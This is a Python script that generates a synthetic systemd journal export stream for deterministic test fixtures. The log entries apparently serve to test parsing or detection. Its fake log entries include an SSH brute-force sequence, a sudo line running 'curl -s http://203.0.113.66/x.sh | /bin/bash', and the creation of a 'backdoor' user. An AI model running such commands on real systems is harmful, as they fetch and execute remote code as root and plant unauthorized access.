#!/usr/bin/env python3
"""Build a synthetic journal export stream (systemd Journal Export Format) on stdout.
Timestamps are fixed so fixtures are deterministic. No real host data."""
import struct, sys

BOOT = "5d6c0f2e8a4b4c1e9f7a3b2c1d0e9f8a"
MACHINE = "0123456789abcdef0123456789abcdef"
T0 = 1709287200_000000  # 2024-03-01T10:00:00Z in microseconds

out = sys.stdout.buffer
n = 0

def entry(dt_s, fields, binary=None):
    global n
    n += 1
    rt = T0 + int(dt_s * 1_000_000)
    lines = [
        f"__REALTIME_TIMESTAMP={rt}",
        f"__MONOTONIC_TIMESTAMP={5_000_000 + int(dt_s * 1_000_000)}",
        f"_BOOT_ID={BOOT}",
        f"_MACHINE_ID={MACHINE}",
        "_HOSTNAME=web1",
    ]
    for k, v in fields.items():
        lines.append(f"{k}={v}")
    out.write(("\n".join(lines) + "\n").encode())
    for k, v in (binary or {}).items():
        out.write(k.encode() + b"\n" + struct.pack("<Q", len(v)) + v + b"\n")
    out.write(b"\n")

ssh = dict(_TRANSPORT="syslog", SYSLOG_FACILITY="10", SYSLOG_IDENTIFIER="sshd", _COMM="sshd",
           _EXE="/usr/sbin/sshd", _SYSTEMD_UNIT="ssh.service", _UID="0", _GID="0")

entry(0, dict(_TRANSPORT="kernel", SYSLOG_FACILITY="0", SYSLOG_IDENTIFIER="kernel", PRIORITY="5",
              MESSAGE="Linux version 5.15.0-91-generic (buildd@lcy02-amd64-045) #101-Ubuntu SMP"))
entry(1, dict(_TRANSPORT="journal", PRIORITY="6", SYSLOG_IDENTIFIER="systemd", _PID="1", _COMM="systemd",
              UNIT="ssh.service", MESSAGE="Started OpenBSD Secure Shell server.",
              MESSAGE_ID="39f53479d3a045ac8e11786248231fbf"))
entry(10, dict(ssh, PRIORITY="6", _PID="1200", SYSLOG_PID="1200",
               MESSAGE="Invalid user admin from 198.51.100.23 port 51234"))
entry(10.5, dict(ssh, PRIORITY="6", _PID="1200", SYSLOG_PID="1200",
                 MESSAGE="Failed password for invalid user admin from 198.51.100.23 port 51234 ssh2"))
entry(12, dict(ssh, PRIORITY="6", _PID="1201", SYSLOG_PID="1201",
               MESSAGE="Failed password for root from 198.51.100.23 port 51240 ssh2"))
entry(14, dict(ssh, PRIORITY="6", _PID="1202", SYSLOG_PID="1202",
               MESSAGE="Failed password for root from 198.51.100.23 port 51244 ssh2"))
entry(60, dict(ssh, PRIORITY="6", _PID="1300", SYSLOG_PID="1300",
               MESSAGE="Accepted password for deploy from 198.51.100.23 port 51300 ssh2"))
entry(120, dict(_TRANSPORT="syslog", SYSLOG_FACILITY="10", SYSLOG_IDENTIFIER="sudo", _COMM="sudo", PRIORITY="5",
                _PID="1400", _UID="1001", _EXE="/usr/bin/sudo",
                MESSAGE="  deploy : TTY=pts/1 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/curl -s http://203.0.113.66/x.sh | /bin/bash"))
entry(180, dict(_TRANSPORT="syslog", SYSLOG_FACILITY="10", SYSLOG_IDENTIFIER="useradd", _COMM="useradd", PRIORITY="6",
                _PID="1500", MESSAGE="new user: name=backdoor, UID=1337, GID=1337, home=/tmp, shell=/bin/sh, from=/dev/pts/1"))
# Long message: well above the 512-byte default compression threshold.
trace = "\n".join(f"  #{i} 0x{0xffffffff81000000 + i * 0x40:016x} in frame_{i}+0x{i * 16:x}" for i in range(40))
entry(240, dict(_TRANSPORT="journal", PRIORITY="2", SYSLOG_IDENTIFIER="myapp", _PID="2000", _COMM="myapp"),
      binary={"MESSAGE": ("myapp crashed with SIGSEGV\n" + trace).encode()})
# A field that is not valid UTF-8 / contains a newline must use the binary export encoding.
entry(300, dict(_TRANSPORT="stdout", PRIORITY="4", SYSLOG_IDENTIFIER="backup.sh", _PID="2100", _SYSTEMD_UNIT="backup.service"),
      binary={"MESSAGE": b"wrote 3 files\nlast: /srv/\xff\xfe.bin"})
# Kernel audit event as journald records it when auditd is not running (_TRANSPORT=audit).
entry(330, dict(_TRANSPORT="audit", SYSLOG_FACILITY="4", SYSLOG_IDENTIFIER="audit", _AUDIT_TYPE="1112",
                _AUDIT_TYPE_NAME="USER_LOGIN", _AUDIT_ID="210", _AUDIT_LOGINUID="1001", _AUDIT_SESSION="5", _PID="1300",
                MESSAGE="USER_LOGIN pid=1300 uid=0 auid=1001 ses=5 subj=unconfined msg='op=login id=1001 exe=\"/usr/sbin/sshd\" hostname=? addr=198.51.100.23 terminal=/dev/pts/1 res=success'"))
entry(360, dict(_TRANSPORT="journal", PRIORITY="6", SYSLOG_IDENTIFIER="systemd", _PID="1",
                MESSAGE="Stopping Journal Service..."))
sys.stderr.write(f"{n} entries\n")
